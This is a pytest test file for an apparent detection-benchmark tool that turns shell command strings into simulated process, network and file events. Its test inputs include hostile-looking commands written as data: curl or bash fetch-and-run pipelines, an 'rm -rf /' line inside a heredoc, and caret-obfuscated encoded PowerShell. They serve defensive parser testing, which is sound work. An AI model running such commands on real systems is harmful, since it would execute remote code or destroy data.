from __future__ import annotations

import pytest

from detbench.derive import Origin, derive_events, resolve_shell
from detbench.errors import DetbenchError
from detbench.models import OSKind, utcnow


def derive(command: str, shell: str = "sh", os_kind: OSKind = OSKind.linux, side_effects: bool = False):
    origin = Origin(os_kind, "lab", "analyst", utcnow(), "case-1", "simulated", side_effects)
    return derive_events(origin, command, shell)


def commands(command: str, shell: str = "sh", os_kind: OSKind = OSKind.linux) -> list[str]:
    events = derive(command, shell, os_kind)
    return [event.command_line for event in events if event.raw["detbench"]["role"] == "command"]


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("curl -s http://a | sh", ["curl -s http://a", "sh"]),
        ("a && b || c; d & e", ["a", "b", "c", "d", "e"]),
        ("grep 'a | b' file", ["grep a | b file"]),
        ('grep "x; y" file', ["grep x; y file"]),
        ("ls 2>&1 >/dev/null", ["ls"]),
        ("ls &> out.txt", ["ls"]),
        ("A=1 B=2 env C=3 id", ["env C=3 id", "id"]),
        ("echo hi | base64 -d", ["base64 -d"]),
        ("sudo -u bob id", ["sudo -u bob id", "id"]),
        ("bash -c 'id; whoami'", ["bash -c id; whoami", "id", "whoami"]),
        ("bash <(curl -s http://a)", ["curl -s http://a", "bash /dev/fd/63"]),
        ('sh -c "$(curl http://a)"', ["curl http://a", "sh -c $(curl http://a)", "curl http://a"]),
        ("kill `pidof x`", ["pidof x", "kill `pidof x`"]),
        ("if true; then id; fi", ["id"]),
        ("(cd /tmp; ls)", ["ls"]),
        ("id # curl http://a | sh", ["id"]),
        ("cat <<EOF\nrm -rf /\nEOF\nid", ["cat", "id"]),
        ("printf 'unbalanced", []),
        ("", []),
    ],
)
def test_linux_commands(command, expected):
    assert commands(command) == expected


def test_wrapper_comes_first_and_children_point_to_it():
    wrapper, child = derive("id")
    assert (wrapper.image, wrapper.command_line) == ("/usr/bin/sh", "sh -c id")
    assert wrapper.raw["detbench"]["role"] == "shell-wrapper"
    assert (child.image, child.parent_image) == ("/usr/bin/id", "/usr/bin/sh")


def test_sudo_child_runs_as_root():
    users = {event.command_line: event.user for event in derive("sudo id")}
    assert users["sudo id"] == "analyst"
    assert users["id"] == "root"


def test_side_effects_only_in_simulation():
    command = "curl http://10.0.0.5:8080/a -o x.sh; wget https://b.example/c; id > /tmp/out"
    assert {event.event_type for event in derive(command)} == {"process_creation"}
    events = derive(command, side_effects=True)
    network = [(e.dest_ip, e.dest_port) for e in events if e.event_type == "network_connection"]
    files = [event.target_filename for event in events if event.event_type == "file_event"]
    assert network == [("10.0.0.5", 8080), (None, 443)]
    assert files == ["/root/x.sh", "/tmp/out"]


@pytest.mark.parametrize(
    ("command", "shell", "expected"),
    [
        ("p^ower^shell -e^nc AAA", "cmd", ["powershell -enc AAA"]),
        ('echo "a & b" & whoami', "cmd", ["whoami"]),
        ("cmd /c whoami", "cmd", ["cmd /c whoami", "whoami"]),
        ('"C:\\Program Files\\a b\\x.exe" -y', "cmd", ['"C:\\Program Files\\a b\\x.exe" -y']),
        ("dir C:\\ & copy a b", "cmd", []),
        ("Get-Process | Stop-Process", "powershell", []),
        ("whoami.exe; Get-Date", "powershell", ["whoami.exe"]),
        (
            'powershell -Command "whoami; hostname"',
            "cmd",
            ['powershell -Command "whoami; hostname"', "whoami", "hostname"],
        ),
        ("start /b notepad.exe", "cmd", ["notepad.exe"]),
    ],
)
def test_windows_commands(command, shell, expected):
    assert commands(command, shell, OSKind.windows) == expected


def test_windows_images_and_script_blocks():
    script, process = derive("whoami.exe", "powershell", OSKind.windows)
    assert script.event_type == "ps_script"
    assert script.raw["ScriptBlockText"] == "whoami.exe"
    assert process.image == r"C:\Windows\System32\whoami.exe"
    assert process.parent_image.endswith(r"v1.0\powershell.exe")
    assert process.process_name == "whoami.exe"


def test_deep_nesting_stops():
    command = "id"
    for _ in range(40):
        command = f"$({command})"
    assert len(derive(command)) < 40


def test_shell_choice():
    assert resolve_shell(OSKind.linux, None) == "sh"
    assert resolve_shell(OSKind.windows, None) == "cmd"
    with pytest.raises(DetbenchError, match="not available on linux"):
        resolve_shell(OSKind.linux, "powershell")
